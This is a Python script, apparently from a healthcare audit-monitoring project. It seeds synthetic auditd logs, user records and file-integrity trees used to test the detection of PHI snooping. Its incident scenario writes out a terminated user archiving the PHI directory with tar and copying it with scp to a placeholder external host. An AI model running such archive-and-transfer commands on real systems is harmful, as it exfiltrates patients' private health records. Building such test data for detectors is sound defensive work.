"""Deterministic synthetic dataset generator (seeded, reproducible).

Generates, under ``data/``:

* ``users.json`` — six synthetic workforce members (one terminated).
* ``normal_week.log`` — one week of routine, mostly in-shift auditd-style
  activity (Dec 1-7, 2026), including two legitimate on-call after-hours
  accesses.
* ``incident.log`` — a single-night PHI snooping / bulk-export scenario
  (Dec 8, 2026) by a terminated user: failed-login burst, 40 distinct PHI
  files read in under an hour, archive + transfer tools.
* ``fim_root/`` — clean monitored tree (PHI files + config files).
* ``fim_incident/`` — the same tree after the incident: one PHI file
  modified, one deleted, one unknown file added.
* ``baseline.json`` — SHA-256 baseline of ``fim_root/``.

All names, paths, hosts and timestamps are synthetic. Run with
``python -m src.seed`` or ``python src/seed.py``.
"""

from __future__ import annotations

import json
import random
import shutil
from datetime import datetime, timedelta, timezone
from pathlib import Path

from .fim import build_baseline, save_baseline

PROJECT_ROOT = Path(__file__).resolve().parent.parent
DATA_DIR = PROJECT_ROOT / "data"

USERS: dict[int, dict] = {
    1001: {"username": "jdoe", "name": "J. Doe", "role": "Registered Nurse",
           "status": "active", "shift_start": "07:00", "shift_end": "19:00"},
    1002: {"username": "asmith", "name": "A. Smith", "role": "Physician",
           "status": "active", "shift_start": "08:00", "shift_end": "18:00",
           "on_call": True},
    1003: {"username": "bwilson", "name": "B. Wilson",
           "role": "Billing Specialist", "status": "active",
           "shift_start": "09:00", "shift_end": "17:00"},
    1004: {"username": "kchen", "name": "K. Chen",
           "role": "Systems Administrator", "status": "active",
           "shift_start": "08:00", "shift_end": "17:00"},
    1005: {"username": "mlee", "name": "M. Lee", "role": "Registered Nurse",
           "status": "terminated", "terminated_on": "2026-11-28",
           "shift_start": "07:00", "shift_end": "19:00"},
    1006: {"username": "rpatel", "name": "R. Patel",
           "role": "Radiology Technician", "status": "active",
           "shift_start": "07:00", "shift_end": "15:00"},
}

PHI_FILES = (
    [f"/srv/phi/patients/PAT-{i:04d}/record.txt" for i in range(1, 31)]
    + [f"/srv/phi/billing/claim-{i:03d}.csv" for i in range(1, 6)]
    + [f"/srv/phi/radiology/image-{i:03d}.dcm" for i in range(1, 6)]
)

NORMAL_TOOLS = ["/usr/bin/less", "/usr/bin/cat", "/usr/bin/grep", "/usr/bin/vim"]


class AuditWriter:
    """Emits auditd-style SYSCALL/PATH/EXECVE/USER_LOGIN record lines."""

    def __init__(self) -> None:
        self.serial = 1000
        self.lines: list[str] = []

    def _emit(self, moment: datetime, record_type: str, body: str) -> None:
        epoch = moment.timestamp()
        sec, ms = int(epoch), int((epoch - int(epoch)) * 1000)
        self.lines.append(
            f"type={record_type} msg=audit({sec}.{ms:03d}:{self.serial}): {body}"
        )
        self.serial += 1

    def _syscall_block(self, moment, uid, exe, comm, syscall, success=True):
        """One SYSCALL record; returns its audit id for the PATH records."""
        epoch = moment.timestamp()
        sec, ms = int(epoch), int((epoch - int(epoch)) * 1000)
        audit_id = f"{sec}.{ms:03d}:{self.serial}"
        self.lines.append(
            "type=SYSCALL msg=audit(" + audit_id + "): "
            f"arch=c000003e syscall={syscall} success={'yes' if success else 'no'} "
            f"exit=0 a0=0 a1=0 a2=0 a3=0 items=1 ppid=1200 pid={2000 + self.serial % 900} "
            f"auid={uid} uid={uid} gid={uid} euid={uid} suid={uid} fsuid={uid} "
            f"egid={uid} sgid={uid} fsgid={uid} tty=pts0 ses=12 "
            f'comm="{comm}" exe="{exe}" key="phi_access"'
        )
        self.serial += 1
        return audit_id

    def _path(self, audit_id: str, name: str) -> None:
        sec, ms, serial = audit_id.replace(":", ".").split(".")
        self.lines.append(
            f'type=PATH msg=audit({sec}.{ms}:{serial}): item=0 name="{name}" '
            "inode=123456 dev=08:01 mode=0100644 ouid=0 ogid=0 rdev=00:00 "
            "nametype=NORMAL cap_fp=0 cap_fi=0"
        )

    def file_open(self, moment, uid, path, exe="/usr/bin/cat", comm="cat"):
        audit_id = self._syscall_block(moment, uid, exe, comm, 257)
        self._path(audit_id, path)

    def execve(self, moment, uid, argv):
        exe = argv[0]
        comm = exe.rsplit("/", 1)[-1]
        audit_id = self._syscall_block(moment, uid, exe, comm, 59)
        argc = " ".join(f'a{i}="{a}"' for i, a in enumerate(argv))
        sec, ms, serial = audit_id.replace(":", ".").split(".")
        self.lines.append(
            f'type=EXECVE msg=audit({sec}.{ms}:{serial}): argc={len(argv)} {argc}'
        )

    def login(self, moment, uid, success=True, addr="10.0.0.5"):
        result = "success" if success else "failed"
        self._emit(
            moment,
            "USER_LOGIN",
            f"pid=789 uid=0 auid={uid} ses=15 "
            f"msg='op=login id={uid} exe=\"/usr/sbin/sshd\" hostname=? "
            f"addr={addr} terminal=ssh res={result}'",
        )

    def text(self) -> str:
        return "\n".join(self.lines) + "\n"


def _dt(day: int, hour: int, minute: int, second: int = 0) -> datetime:
    return datetime(2026, 12, day, hour, minute, second, tzinfo=timezone.utc)


def generate_normal_week(rng: random.Random) -> str:
    """Routine week: in-shift PHI reads, logins, normal tools."""
    w = AuditWriter()
    active = [u for u in USERS if USERS[u]["status"] == "active"]
    for day in range(1, 8):  # Dec 1-7, 2026
        for uid in active:
            user = USERS[uid]
            start = int(user["shift_start"].split(":")[0])
            end = int(user["shift_end"].split(":")[0])
            # Morning login.
            w.login(_dt(day, start, rng.randint(0, 20)), uid)
            # A few PHI file opens during the shift.
            for _ in range(rng.randint(3, 6)):
                hour = rng.randint(start, end - 1)
                minute = rng.randint(0, 59)
                w.file_open(
                    _dt(day, hour, minute, rng.randint(0, 59)),
                    uid,
                    rng.choice(PHI_FILES),
                    exe=rng.choice(NORMAL_TOOLS),
                    comm=rng.choice(["less", "cat", "grep", "vim"]),
                )
            # Occasional ordinary tool use.
            if rng.random() < 0.7:
                tool = rng.choice(NORMAL_TOOLS)
                w.execve(
                    _dt(day, rng.randint(start, end - 1), rng.randint(0, 59)),
                    uid,
                    [tool, rng.choice(PHI_FILES)],
                )
        # Two isolated failed logins (below the burst threshold).
        if day in (2, 5):
            w.login(_dt(day, 9, 15), 1003, success=False)
    # Two legitimate on-call after-hours accesses by the physician.
    w.file_open(_dt(3, 23, 10), 1002, "/srv/phi/patients/PAT-0004/record.txt")
    w.file_open(_dt(6, 22, 40), 1002, "/srv/phi/patients/PAT-0011/record.txt")
    return w.text()


def generate_incident() -> str:
    """Dec 8, 2026: terminated user snoops and bulk-exports PHI."""
    w = AuditWriter()
    uid = 1005  # mlee, terminated 2026-11-28
    # Failed-login burst, then a successful login (account never disabled).
    for minute in range(0, 12, 2):
        w.login(_dt(8, 2, minute), uid, success=False, addr="10.0.0.99")
    w.login(_dt(8, 2, 9), uid, success=True, addr="10.0.0.99")
    # Bulk read: 40 distinct PHI files in under an hour.
    moment = _dt(8, 2, 10)
    for i, path in enumerate(PHI_FILES[:40]):
        w.file_open(moment + timedelta(minutes=i), uid, path)
    # Archive the PHI tree, then transfer it out.
    w.execve(_dt(8, 3, 10), uid, ["tar", "-czf", "/tmp/export.tar.gz", "/srv/phi"])
    w.execve(
        _dt(8, 3, 15), uid,
        ["scp", "/tmp/export.tar.gz", "external@example.invalid:/tmp/"],
    )
    return w.text()


def build_fim_trees() -> None:
    """Clean tree + post-incident tree (1 modified, 1 deleted, 1 added)."""
    clean = DATA_DIR / "fim_root"
    incident = DATA_DIR / "fim_incident"
    for tree in (clean, incident):
        shutil.rmtree(tree, ignore_errors=True)
    for i in range(1, 13):
        path = clean / "phi" / "patients" / f"PAT-{i:04d}" / "record.txt"
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(f"Synthetic PHI record PAT-{i:04d}\n", encoding="utf-8")
    (clean / "config").mkdir(parents=True, exist_ok=True)
    (clean / "config" / "auditd.conf").write_text(
        "# synthetic auditd config\nlog_format = RAW\n", encoding="utf-8"
    )
    (clean / "config" / "sshd_config").write_text(
        "# synthetic sshd config\nPermitRootLogin no\n", encoding="utf-8"
    )
    shutil.copytree(clean, incident)
    # Incident changes.
    (incident / "phi" / "patients" / "PAT-0003" / "record.txt").write_text(
        "Synthetic PHI record PAT-0003 -- ALTERED\n", encoding="utf-8"
    )
    (incident / "phi" / "patients" / "PAT-0007" / "record.txt").unlink()
    (incident / "phi" / "patients" / "UNKNOWN-export.txt").write_text(
        "untracked file\n", encoding="utf-8"
    )


def generate_all() -> dict[str, int]:
    """Write every seeded artifact. Returns event counts per log."""
    DATA_DIR.mkdir(parents=True, exist_ok=True)
    rng = random.Random(42)
    (DATA_DIR / "users.json").write_text(
        json.dumps(USERS, indent=2), encoding="utf-8"
    )
    normal = generate_normal_week(rng)
    incident = generate_incident()
    (DATA_DIR / "normal_week.log").write_text(normal, encoding="utf-8")
    (DATA_DIR / "incident.log").write_text(incident, encoding="utf-8")
    build_fim_trees()
    save_baseline(build_baseline(DATA_DIR / "fim_root"), DATA_DIR / "baseline.json")
    from .audit_parser import parse_log_text

    return {
        "normal_week_events": len(parse_log_text(normal)),
        "incident_events": len(parse_log_text(incident)),
    }


if __name__ == "__main__":
    counts = generate_all()
    print(f"normal_week.log: {counts['normal_week_events']} events")
    print(f"incident.log: {counts['incident_events']} events")
